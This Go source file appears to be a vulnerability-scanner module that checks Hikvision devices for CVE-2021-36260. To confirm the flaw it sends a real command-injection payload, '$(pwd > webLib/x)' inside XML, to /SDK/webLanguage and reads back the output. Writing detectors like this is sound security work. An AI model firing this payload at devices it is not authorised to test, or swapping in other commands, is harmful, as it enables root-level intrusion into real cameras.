package modules

import "strings"

const cve202136260ID = "CVE-2021-36260"

type cve202136260 struct{}

func init() { Register(&cve202136260{}) }

func (m *cve202136260) ID() string       { return cve202136260ID }
func (m *cve202136260) Vendor() string   { return "hikvision" }
func (m *cve202136260) Severity() string { return "critical" }
func (m *cve202136260) Description() string {
	return "Hikvision unauthenticated command injection - crafted XML in /SDK/webLanguage executes shell commands as root"
}

func (m *cve202136260) Detect(ctx *ScanContext) *Match {
	if !ctx.HasBrand("hikvision") {
		return nil
	}
	if ev := m.probeWebLanguage(ctx); ev != "" {
		return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "high", Evidence: ev}
	}
	return nil
}

func (m *cve202136260) probeWebLanguage(ctx *ScanContext) string {
	payload := []byte(`<?xml version="1.0" encoding="UTF-8"?><language>$(pwd > webLib/x)</language>`)
	_, _, err := ctx.Put("/SDK/webLanguage", payload,
		"application/x-www-form-urlencoded; charset=UTF-8")
	if err != nil {
		return ""
	}
	resp, body, err := ctx.Get("/x")
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	trimmed := strings.TrimSpace(string(body))
	if trimmed == "/home" || trimmed == "/" || trimmed == "/mnt" {
		return "/SDK/webLanguage accepted a command injection payload and executed it as root"
	}
	if len(trimmed) < 64 && strings.HasPrefix(trimmed, "/") && !strings.Contains(trimmed, "<") {
		return "/SDK/webLanguage accepted a command injection payload and executed it as root"
	}
	return ""
}
